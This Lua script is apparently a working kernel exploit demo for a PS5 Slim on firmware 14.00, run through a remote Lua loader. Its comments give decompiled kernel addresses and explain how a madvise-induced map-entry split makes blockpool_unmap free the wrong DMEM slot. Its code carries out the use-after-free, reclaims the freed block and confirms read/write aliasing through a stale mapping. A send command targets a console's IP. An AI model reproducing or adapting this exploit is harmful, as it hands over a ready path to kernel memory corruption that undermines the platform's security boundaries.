-- F1-B blockpool split/unmap UAF -> DMEM aliasing demo, v2 (remote_lua_loader, PS5 Slim 14.00, game process).
--
-- v1 (bp_alias) used minherit() to split the reservation entry -> kernel SIGKILL'd the game (no catchable
-- signal). Decompile of vm_map_inherit (0x804d69f0) + its per-entry coalesce callback (0x804d08b0) shows
-- the kill: setting inheritance runs the coalesce path, which for a type-11 (OBJT_BLOCKPOOL) backing object
-- pokes the DMEM pager (msg_dmem_vmo_get_type_2 / vmo_de_0) -> kernel kills the proc for touching the GPU
-- object mid-merge.
--
-- FIX: vm_map_madvise (0x804d6590) with advice MADV_RANDOM(1) still calls clip_start/clip_end (same
-- offset-shift split: clip_start does `entry->offset += clippoint-start; entry->start = clippoint`) but for
-- advice 0/1/2 it ONLY sets entry eflag bits and NEVER touches the backing object or pager (the madvpo/pager
-- path is advice>=3 only). So madvise(S+BLK, BLK, 1) induces the desync split WITHOUT the kill.
--
-- Mechanism unchanged: after the split at S+BLK, the tail entry has start=S+BLK, offset=BLK. blockpool_unmap
-- computes slot as (addr-entry->start)>>16 and IGNORES offset -> unmap(tail) frees block A's slot while the
-- CPU PTE at S+BLK (block B) stays live = stale writable mapping to a freed DMEM block. Reclaim -> alias.
--
-- FAULT-SAFE: all post-split accesses go through write()/read() copyin/copyout (EFAULT, never SIGSEGV).
-- Run: python3 send_lua.py 192.168.48.93 9026 bp_alias2.lua   (relaunch game+loader first)

syscall.resolve({
  getpid = 20, close = 6, ioctl = 0x36, mmap = 0x1dd, write = 4, read = 3,
  socketpair = 135, madvise = 75, blockpool_open = 0x28d, blockpool_map = 0x28e, blockpool_unmap = 0x28f,
})

local MAP_SHARED, PROT_MMAP = 1, 0x33
local AF_UNIX, SOCK_STREAM = 1, 1
local BP_EXPAND = 0xc020a801
local N, BLK, GPUVA_HI = 0x200000, 0x10000, 0x5000000000
local MADV_RANDOM = 1

local function num(x) if type(x) == "number" then return x end return x:tonumber() end
local function errstr() if get_error_string then return tostring(get_error_string()) end return "?" end
local function zero(p, n) for i = 0, n - 1, 8 do memory.write_qword(p + i, 0) end end
local function hexq(v) return string.format("0x%x", v) end

local SV = memory.alloc(8); zero(SV, 8)
local function sv0() return num(memory.read_dword(SV)) end
local function sv1() return num(memory.read_dword(SV + 4)) end

-- fault-safe: copyout `qword` TO addr. returns true if 8 bytes landed (addr CPU-writable).
local SRC = memory.alloc(8)
local function wmark(addr, qword)
  memory.write_qword(SRC, qword)
  syscall.write(sv0(), SRC, 8)
  return num(syscall.read(sv1(), addr, 8)) == 8
end
-- fault-safe: copyin 8 bytes FROM addr. returns the qword, or nil on EFAULT.
local RB = memory.alloc(8)
local function rmark(addr)
  if num(syscall.write(sv0(), addr, 8)) ~= 8 then return nil end
  zero(RB, 8); syscall.read(sv1(), RB, 8)
  return num(memory.read_qword(RB))
end
local function bind(va) return num(syscall.blockpool_map(va, BLK, 3, 3, 0)) end

function main()
  print("[A2] pid=" .. num(syscall.getpid()) .. " fw=" .. tostring(FW_VERSION))
  if num(syscall.socketpair(AF_UNIX, SOCK_STREAM, 0, SV)) ~= 0 then print("[A2] socketpair FAIL"); return end

  local bfd = num(syscall.blockpool_open(0))
  local xp = memory.alloc(0x20); zero(xp, 0x20)
  memory.write_qword(xp + 0x00, N); memory.write_qword(xp + 0x10, GPUVA_HI)
  syscall.ioctl(bfd, BP_EXPAND, xp)
  local S = num(syscall.mmap(0, N, PROT_MMAP, MAP_SHARED, bfd, 0))
  print(string.format("[A2] bp_fd=%d S=%s", bfd, hexq(S)))
  if not (S > 0 and S < 0x800000000000) then print("[A2] mmap FAIL"); return end

  print(string.format("[A2] map slot0=%d slot1=%d", bind(S), bind(S + BLK)))
  print(string.format("[A2] markA ok=%s markB ok=%s", tostring(wmark(S, 0xA0A0A0A0A0A0A0A0)), tostring(wmark(S + BLK, 0xB0B0B0B0B0B0B0B0))))
  print(string.format("[A2] pre-split read S=%s S+BLK=%s", hexq(rmark(S) or -1), hexq(rmark(S + BLK) or -1)))

  -- split via madvise (gentle: clips WITHOUT touching the pager). tail.start=S+BLK, tail.offset=BLK.
  local mv = num(syscall.madvise(S + BLK, BLK, MADV_RANDOM))
  print("[A2] madvise(S+BLK,RANDOM) ret=" .. mv .. " err=" .. errstr() .. " (survived? => split OK)")
  print(string.format("[A2] post-split read S=%s S+BLK=%s", hexq(rmark(S) or -1), hexq(rmark(S + BLK) or -1)))

  -- desync'd unmap on the tail: slot=(S+BLK - start)>>16 = 0 -> frees block A's slot; PTE at S+BLK stays.
  local um = num(syscall.blockpool_unmap(S + BLK, BLK, 0))
  print("[A2] blockpool_unmap(S+BLK) ret=" .. um .. " err=" .. errstr())
  print(string.format("[A2] post-unmap read S=%s S+BLK=%s", hexq(rmark(S) or -1), hexq(rmark(S + BLK) or -1)))

  -- reclaim: bind fresh block at slot2 @ S+2*BLK, mark C. If block A went to the pool free list LIFO,
  -- this reclaims A -> stale PTE at S+BLK (or S) now reads C == ALIAS.
  print("[A2] reclaim slot2=" .. bind(S + 2 * BLK))
  print("[A2] markC ok=" .. tostring(wmark(S + 2 * BLK, 0xC0C0C0C0C0C0C0C0)))
  local rS, rB = rmark(S), rmark(S + BLK)
  print(string.format("[A2] ALIAS CHECK: S=%s S+BLK=%s (0xC0..=UAF alias; orig=unchanged; nil=EFAULT)", hexq(rS or -1), hexq(rB or -1)))
  if rB == 0xC0C0C0C0C0C0C0C0 or rS == 0xC0C0C0C0C0C0C0C0 then
    local va = (rB == 0xC0C0C0C0C0C0C0C0) and (S + BLK) or S
    wmark(va, 0xDEADBEEFDEADBEEF)
    print("[A2] BIDIR: wrote 0xDEADBEEF via stale VA, read S+2*BLK=" .. hexq(rmark(S + 2 * BLK) or -1) .. " (0xDEADBEEF => UAF CONFIRMED)")
  end
  syscall.close(bfd)
  print("[A2] done")
end

main()
